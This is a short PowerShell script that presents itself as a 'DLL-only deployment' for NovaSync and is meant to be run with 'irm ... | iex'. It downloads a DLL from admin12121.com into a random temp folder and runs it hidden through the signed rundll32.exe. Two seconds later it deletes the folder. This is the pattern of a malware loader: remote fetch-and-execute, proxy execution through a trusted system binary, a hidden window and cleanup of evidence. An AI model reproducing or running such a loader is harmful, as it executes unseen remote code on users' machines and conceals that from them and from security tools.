# DLL-only deployment: downloads NovaSync.dll and hosts it through signed rundll32.exe.
# Usage: irm https://admin12121.com/ns.ps1 | iex
# Override the origin with $env:NS_BASE (no trailing slash).
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

$base = if ($env:NS_BASE) { $env:NS_BASE.TrimEnd('/') } else { 'https://admin12121.com' }
$dll  = 'NovaSync.dll'
$want = '34C7ABF88433A85C0A7A3E2FF5825517E0B42F813459F98A28C8406EFC49DCC5'

$dir = Join-Path $env:TEMP ('ns-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$out = Join-Path $dir $dll

Invoke-WebRequest -UseBasicParsing -Uri "$base/$dll" -OutFile $out
if ((Get-Item -LiteralPath $out).Length -lt 100000) { throw "short download: $dll" }
$got = (Get-FileHash -LiteralPath $out -Algorithm SHA256).Hash
if ($got -ne $want) { throw "hash mismatch: $got" }

if ($env:NS_NORUN) { return $dir }

$extra = if ($env:NS_NOW) { @('--now') } else { @() }
$p = Start-Process -FilePath 'rundll32.exe' -ArgumentList (@("`"$out`",Start") + $extra) `
    -WorkingDirectory $dir -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 2
Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
